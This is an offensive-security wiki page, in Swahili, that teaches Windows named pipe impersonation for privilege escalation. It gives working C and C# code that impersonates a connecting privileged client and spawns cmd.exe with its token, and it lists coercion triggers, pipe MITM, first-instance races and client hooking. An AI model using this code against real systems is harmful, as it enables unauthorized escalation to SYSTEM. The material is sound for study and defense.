# <span class="translation-source-anchor" id="named-pipe-client-impersonation"></span>Kuiga Utambulisho wa Mteja wa Named Pipe

{{#include ../../banners/hacktricks-training.md}}

Uigaji wa mteja wa Named Pipe ni mbinu ya ndani ya mfumo ya kupandisha mamlaka inayowezesha uzi wa seva ya named pipe kuchukua muktadha wa usalama wa mteja anayeunganishwa nayo. Kwa vitendo, mshambulizi anayeweza kuendesha msimbo akiwa na SeImpersonatePrivilege anaweza kulazimisha mteja mwenye mamlaka ya juu (kwa mfano, huduma ya SYSTEM) kuunganishwa na pipe inayodhibitiwa na mshambulizi, kisha kuita ImpersonateNamedPipeClient, kunakili tokeni inayopatikana kuwa tokeni msingi, na kuanzisha mchakato kama mteja (mara nyingi NT AUTHORITY\SYSTEM).<sup>[[2]](#references)</sup>

Ukurasa huu unaangazia mbinu kuu. Kwa minyororo ya matumizi mabaya ya kuanzia mwanzo hadi mwisho inayolazimisha SYSTEM kuunganishwa na pipe yako, angalia kurasa za familia ya Potato zilizorejelewa hapa chini.

## <span class="translation-source-anchor" id="tldr"></span>Kwa kifupi
- Unda named pipe: \\.\pipe\<random> kisha usubiri muunganisho.
- Fanya kipengele chenye mamlaka ya juu kiunganishwe nayo (spooler/DCOM/EFSRPC/n.k.).
- Soma angalau ujumbe mmoja kutoka kwenye pipe, kisha ita ImpersonateNamedPipeClient.
- Fungua tokeni ya uigaji kutoka kwenye uzi wa sasa, tumia DuplicateTokenEx(TokenPrimary), kisha CreateProcessWithTokenW/CreateProcessAsUser ili kupata mchakato wa SYSTEM.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="requirements-and-key-apis"></span>Mahitaji na API muhimu
- Kwa kawaida, mchakato/uzi unaoita huhitaji mamlaka haya:
  - SeImpersonatePrivilege ili kuiga kwa mafanikio mteja anayeunganishwa na kutumia CreateProcessWithTokenW.
  - Vinginevyo, baada ya kuiga SYSTEM, unaweza kutumia CreateProcessAsUser, ambayo huenda ikahitaji SeAssignPrimaryTokenPrivilege na SeIncreaseQuotaPrivilege (haya hutimizwa unapokuwa unaiga SYSTEM).
- API kuu zinazotumika:<sup>[[1]](#references)[[4]](#references)</sup>
  - CreateNamedPipe / ConnectNamedPipe
  - ReadFile/WriteFile (lazima usome angalau ujumbe mmoja kabla ya kuiga)
  - ImpersonateNamedPipeClient na RevertToSelf
  - OpenThreadToken, DuplicateTokenEx(TokenPrimary)
  - CreateProcessWithTokenW au CreateProcessAsUser
- Kiwango cha uigaji: ili kutekeleza vitendo muhimu ndani ya mfumo wa ndani, mteja lazima aruhusu SecurityImpersonation (chaguo-msingi kwa wateja wengi wa ndani wa RPC/named-pipe). Wateja wanaweza kupunguza kiwango hiki kwa SECURITY_SQOS_PRESENT | SECURITY_IDENTIFICATION wanapofungua pipe.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="minimal-win32-workflow-c"></span>Mtiririko mdogo wa kazi wa Win32 (C)
```c
// Minimal skeleton (no error handling hardening for brevity)
#include <windows.h>
#include <stdio.h>

int main(void) {
    LPCSTR pipe = "\\\\.\\pipe\\evil";
    HANDLE hPipe = CreateNamedPipeA(
        pipe,
        PIPE_ACCESS_DUPLEX,
        PIPE_TYPE_MESSAGE | PIPE_READMODE_MESSAGE | PIPE_WAIT,
        1, 0, 0, 0, NULL);

    if (hPipe == INVALID_HANDLE_VALUE) return 1;

    // Wait for privileged client to connect (see Triggers section)
    if (!ConnectNamedPipe(hPipe, NULL)) return 2;

    // Read at least one message before impersonation
    char buf[4]; DWORD rb = 0; ReadFile(hPipe, buf, sizeof(buf), &rb, NULL);

    // Impersonate the last message sender
    if (!ImpersonateNamedPipeClient(hPipe)) return 3; // ERROR_CANNOT_IMPERSONATE==1368

    // Extract and duplicate the impersonation token into a primary token
    HANDLE impTok = NULL, priTok = NULL;
    if (!OpenThreadToken(GetCurrentThread(), TOKEN_ALL_ACCESS, FALSE, &impTok)) return 4;
    if (!DuplicateTokenEx(impTok, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &priTok)) return 5;

    // Spawn as the client (often SYSTEM). CreateProcessWithTokenW requires SeImpersonatePrivilege.
    STARTUPINFOW si = { .cb = sizeof(si) }; PROCESS_INFORMATION pi = {0};
    if (!CreateProcessWithTokenW(priTok, LOGON_NETCREDENTIALS_ONLY,
                                 L"C\\\\Windows\\\\System32\\\\cmd.exe", NULL,
                                 0, NULL, NULL, &si, &pi)) {
        // Fallback: CreateProcessAsUser after you already impersonated SYSTEM
        CreateProcessAsUserW(priTok, L"C\\\\Windows\\\\System32\\\\cmd.exe", NULL,
                             NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi);
    }

    RevertToSelf(); // Restore original context
    return 0;
}
```
Notes:
- Ikiwa ImpersonateNamedPipeClient itarudisha ERROR_CANNOT_IMPERSONATE (1368), hakikisha kwamba umesoma kutoka kwenye pipe kwanza na kwamba mteja hakuzuia uigaji hadi kiwango cha Identification.
- Inapendekezwa kutumia DuplicateTokenEx pamoja na SecurityImpersonation na TokenPrimary ili kuunda tokeni msingi inayofaa kuanzisha mchakato.

## <span class="translation-source-anchor" id="net-quick-example"></span>Mfano mfupi wa .NET
Katika .NET, NamedPipeServerStream inaweza kuiga utambulisho kupitia RunAsClient. Baada ya kuiga utambulisho, nakili tokeni ya uzi na uunde mchakato.
```csharp
using System; using System.IO.Pipes; using System.Runtime.InteropServices; using System.Diagnostics;
class P {
  [DllImport("advapi32", SetLastError=true)] static extern bool OpenThreadToken(IntPtr t, uint a, bool o, out IntPtr h);
  [DllImport("advapi32", SetLastError=true)] static extern bool DuplicateTokenEx(IntPtr e, uint a, IntPtr sd, int il, int tt, out IntPtr p);
  [DllImport("advapi32", SetLastError=true, CharSet=CharSet.Unicode)] static extern bool CreateProcessWithTokenW(IntPtr hTok, int f, string app, string cmd, int c, IntPtr env, string cwd, ref ProcessStartInfo si, out Process pi);
  static void Main(){
    using var s = new NamedPipeServerStream("evil", PipeDirection.InOut, 1);
    s.WaitForConnection();
    // Ensure client sent something so the token is available
    s.RunAsClient(() => {
      IntPtr t; if(!OpenThreadToken(Process.GetCurrentProcess().Handle, 0xF01FF, false, out t)) return; // TOKEN_ALL_ACCESS
      IntPtr p; if(!DuplicateTokenEx(t, 0xF01FF, IntPtr.Zero, 2, 1, out p)) return; // SecurityImpersonation, TokenPrimary
      var psi = new ProcessStartInfo("C\\Windows\\System32\\cmd.exe");
      Process pi; CreateProcessWithTokenW(p, 2, null, null, 0, IntPtr.Zero, null, ref psi, out pi);
    });
  }
}
```

## <span class="translation-source-anchor" id="common-triggerscoercions-to-get-system-to-your-pipe"></span>Vichochezi/mbinu za kawaida za kulazimisha SYSTEM iunganishe kwenye bomba lako
Mbinu hizi hulazimisha huduma zenye mapendeleo kuunganisha kwenye bomba lako lenye jina ili uweze kuziiga:
- Kichochezi cha RPC cha Print Spooler (PrintSpoofer)
- Aina za uanzishaji wa DCOM/akisi ya NTLM (RoguePotato/JuicyPotato[NG], GodPotato)
- Mabomba ya EFSRPC (EfsPotato/SharpEfsPotato)

Tazama matumizi ya kina na uoanifu hapa:

-
{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}
-
{{#ref}}
juicypotato.md
{{#endref}}

Ikiwa unahitaji tu mfano kamili wa kuunda bomba na kuiga utambulisho ili kuzindua SYSTEM kupitia kichochezi cha huduma, tazama:

-
{{#ref}}
from-high-integrity-to-system-with-name-pipes.md
{{#endref}}
-
{{#ref}}
service-triggers.md
{{#endref}}

## <span class="translation-source-anchor" id="named-pipe-ipc-abuse--mitm-acls-first-instance-races-client-hooking"></span>Matumizi Mabaya ya IPC ya Bomba Lenye Jina na MITM (ACL, Mashindano ya Instance ya Kwanza, Uingiliaji wa Mteja)

Huduma yenye mapendeleo na mchakato wenye mapendeleo ya chini zinapowasiliana kupitia `\\.\pipe\...`, lichukulie bomba hilo kama mpaka mwingine wowote wa IPC usioaminika. Mbali na uigaji wa utambulisho wa kawaida upande wa seva, ACL dhaifu za bomba, bendera zisizo salama za uundaji, na maamuzi ya uaminifu upande wa mteja yote yanaweza kuwa mbinu za kuongeza mapendeleo kwenye mfumo wa ndani.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="enumerate-candidate-pipes-first"></span>Kwanza orodhesha mabomba yanayoweza kufaa
- Orodhesha mabomba haraka kutoka PowerShell: `Get-ChildItem \\.\pipe\`
- `pipelist64.exe` ya Sysinternals ni muhimu kutambua idadi ya instance na mabomba yenye instance moja.
- Zipa kipaumbele majina yanayotumiwa na huduma zinazoendeshwa kama `SYSTEM`, hasa visaidizi, visasishaji, vizindua na wawezeshaji wa kiolesura cha mtumiaji.

### <span class="translation-source-anchor" id="mitm-via-permissive-dacls-and-extra-pipe-instances"></span>MITM kupitia DACL ruhusu na instance za ziada za bomba
- Mchakato wowote unaoweza kuwasiliana na seva yenye mapendeleo tayari unaweza kujaribu kuharibu itifaki yake na kutafuta amri zenye mapendeleo.<sup>[[7]](#references)</sup>
- Hali ya kuvutia zaidi ni pale DACL inapotoa `FILE_GENERIC_WRITE`/`GENERIC_WRITE` kwenye kifaa cha bomba. Kwa mabomba yenye jina, hii inajumuisha kwa njia isiyo ya moja kwa moja `FILE_CREATE_PIPE_INSTANCE` (`FILE_APPEND_DATA` hutumia biti hiyo hiyo), kwa hivyo mshambuliaji anaweza kuunda instance nyingine ya seva yenye jina lilelile.
- Kwa kuwa instance hupangwa kwa mfuatano wa FIFO, instance zilizoundwa na mshambuliaji na zile halali zinaweza kupishana: unda instance ghushi kwa `CreateNamedPipe`, kisha fungua jina lilelile la bomba kwa `CreateFile`, na usubiri mteja halisi aunganishwe kwenye instance ya seva ghushi ya bomba.
- Matokeo: chunguza, rekebisha, peleka tena au vuruga mpangilio wa IPC yenye mapendeleo bila kuhitaji kumiliki mchakato asilia wa seva.

### <span class="translation-source-anchor" id="first-instance-race-on-pipe-security-descriptors"></span>Mashindano ya instance ya kwanza kwenye vifafanuzi vya usalama vya bomba
- `lpSecurityAttributes` hufafanua DACL tu wakati instance ya kwanza ya jina la bomba inapoundwa.<sup>[[4]](#references)[[7]](#references)</sup>
- Ikiwa huduma yenye mapendeleo itaanza kwa kuchelewa na haitumii `FILE_FLAG_FIRST_PIPE_INSTANCE`, mshambuliaji anaweza kuunda jina la bomba mapema kwa DACL ruhusu, kisha kuruhusu huduma iunde instance zinazofuata chini ya muktadha wa usalama uliochaguliwa na mshambuliaji.
- Hii hubadilisha uanzishaji wa huduma kuwa hali ya mashindano: shinda nafasi ya kuunda mfano wa kwanza, kisha unganisha au fanya MITM kwa wateja wanaofuata kwa kutumia ACL iliyodhoofishwa.
- Hatua ya kujikinga kwa watetezi, na jambo muhimu la kukagua kwa washambuliaji: angalia kama `CreateNamedPipe(..., dwOpenMode, ...)` inajumuisha `FILE_FLAG_FIRST_PIPE_INSTANCE`. Ikiwa sivyo, jaribu kuunda bomba kabla ya huduma kuanza.

### <span class="translation-source-anchor" id="pidsignature-checks-are-hardening-not-a-boundary"></span>Ukaguzi wa PID/sahihi ni uimarishaji, si mpaka wa usalama
- Baadhi ya bidhaa hujaribu kuzuia ufikiaji kwa kukagua `GetNamedPipeClientProcessId`, njia ya picha ya mchakato, au mtia saini wa Authenticode wa mteja anayeunganisha.<sup>[[7]](#references)</sup>
- Hili husaidia tu hadi uingize msimbo kwenye mteja halali: ukiwa ndani ya mchakato unaoaminika, unarithi muktadha halisi wa PID/picha/sahihi ambao seva inatarajia.
- Kwa programu za kompyuta ya mezani zilizogawanywa, kuweka zana za uchunguzi kwenye mchakato wa UI/helper wenye ruhusa za chini mara nyingi ni rahisi kuliko kushambulia huduma ya `SYSTEM` moja kwa moja.

### <span class="translation-source-anchor" id="hook-the-client-according-to-its-io-model"></span>Hook mteja kulingana na modeli yake ya I/O
- I/O ya kisawazishaji: zuia `NtWriteFile` kabla ya syscall kutumia bafa, na kagua/rekebisha `NtReadFile` baada ya kurejea.<sup>[[7]](#references)</sup>
- I/O iliyopishanishwa: hifadhi `OVERLAPPED`/`IoStatusBlock` inayoonekana katika `NtReadFile`, kisha kagua bafa baada ya `GetOverlappedResult` au usubiri husika kukamilika.
- Milango ya ukamilishaji: `GetQueuedCompletionStatus` hufikia `NtRemoveIoCompletion`; `ApcContext` inayorejeshwa huunganisha na `OVERLAPPED` iliyotumiwa na usomaji wa awali, ambayo ndiyo njia sahihi ya kupata bafa ambayo sasa imejazwa.
- Ratiba za ukamilishaji (`ReadFileEx`): callback ya ukamilishaji huwasilishwa kama APC. Ukitaka kuchezea data iliyorejeshwa au kuingiza majibu bandia, weka hook kwenye ratiba halisi ya ukamilishaji na, kwa uingizaji maalum, tumia kisambazaji cha `QueueUserAPC` chenye hoja moja kinachounda upya hoja 3 zinazotarajiwa na ratiba hiyo.<sup>[[5]](#references)[[7]](#references)</sup>

### <span class="translation-source-anchor" id="tooling-notes"></span>Vidokezo kuhusu zana
- [pipetap](https://sensepost.com/blog/2025/pipetap-a-windows-named-pipe-proxy-tool/) hukadiria upya trafiki ya bomba lenye jina kupitia DLL saidizi iliyoingizwa, na hutoa mtiririko wa kazi unaofanana na Burp wa kuhariri/kucheza tena.<sup>[[6]](#references)</sup>
- [thats_no_pipe](https://github.com/synacktiv/thats_no_pipe) hutumia mbinu inayotegemea Frida na hulenga kuweka hook kwenye `NtReadFile`/`NtWriteFile` pamoja na njia za async/ukamilishaji zilizo hapo juu, kisha kusambaza trafiki kwenye mtiririko wa kazi wa kuhariri unaotumia WebSocket.<sup>[[7]](#references)[[8]](#references)</sup>

```bash
pip install pipetap
```

```python
import pipetap
client = pipetap.Client(("127.0.0.1", 47001))
client.write(b"OP\x00\x01...")
```

### <span class="translation-source-anchor" id="operational-considerations"></span>Mazingatio ya kiutendaji
- Mabomba yenye majina yana ucheleweshaji mdogo; kusitisha kwa muda mrefu wakati wa kuhariri mabafa kunaweza kusababisha huduma zisizostahimili hitilafu kukwama.<sup>[[7]](#references)</sup>
- Wateja wanaotumia Overlapped/completion-port/APC wanahitaji hook tofauti na mitego rahisi ya `ReadFile`/`WriteFile`.
- Kuingiza msimbo kwenye mteja anayeaminika husababisha shughuli zinazoonekana na kwa ujumla ni bora kuhifadhiwa kwa ajili ya kuunda na kuchunguza matumizi mabaya ya udhaifu, kuchanganua itifaki kwa uhandisi wa kurudi nyuma, au kufanya fuzzing kwenye maabara ya ndani.

## <span class="translation-source-anchor" id="troubleshooting-and-gotchas"></span>Utatuzi wa matatizo na mambo ya kuzingatia
- Lazima usome angalau ujumbe mmoja kutoka kwenye bomba kabla ya kuita ImpersonateNamedPipeClient; la sivyo utapata ERROR_CANNOT_IMPERSONATE (1368).<sup>[[1]](#references)</sup>
- Mteja akiunganisha kwa SECURITY_SQOS_PRESENT | SECURITY_IDENTIFICATION, seva haiwezi kujifanya kuwa mteja kikamilifu; angalia kiwango cha kujifanya cha tokeni kupitia GetTokenInformation(TokenImpersonationLevel).<sup>[[3]](#references)</sup>
- CreateProcessWithTokenW inahitaji SeImpersonatePrivilege kwa mpigaji. Ikishindwa kwa ERROR_PRIVILEGE_NOT_HELD (1314), tumia CreateProcessAsUser baada ya kujifanya SYSTEM.
- Hakikisha kifafanuzi cha usalama cha bomba lako kinaruhusu huduma lengwa kuunganisha ukikiimarisha; kwa chaguomsingi, mabomba yaliyo chini ya \\.\pipe yanafikiwa kulingana na DACL ya seva.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Windows: nyaraka za ImpersonateNamedPipeClient](https://learn.microsoft.com/en-us/windows/win32/api/namedpipeapi/nf-namedpipeapi-impersonatenamedpipeclient)
- [2] [ired.team: kupandisha ruhusa kupitia mabomba yenye majina ya Windows](https://ired.team/offensive-security/privilege-escalation/windows-namedpipes-privilege-escalation)
- [3] [Microsoft: Usalama wa Mabomba Yenye Majina na Haki za Ufikiaji](https://learn.microsoft.com/en-us/windows/win32/ipc/named-pipe-security-and-access-rights)
- [4] [Microsoft: kazi ya CreateNamedPipe](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createnamedpipea)
- [5] [Microsoft: Seva ya Bomba Lenye Jina Inayotumia Taratibu za Kukamilisha](https://learn.microsoft.com/en-us/windows/win32/ipc/named-pipe-server-using-completion-routines)
- [6] [pipetap – zana ya proksi ya bomba lenye jina la Windows](https://sensepost.com/blog/2025/pipetap-a-windows-named-pipe-proxy-tool/)
- [7] [Synacktiv: Kunasa Mabomba Yenye Majina ya Windows](https://www.synacktiv.com/en/publications/hooking-windows-named-pipes.html)
- [8] [Synacktiv: thats_no_pipe](https://github.com/synacktiv/thats_no_pipe)

{{#include ../../banners/hacktricks-training.md}}
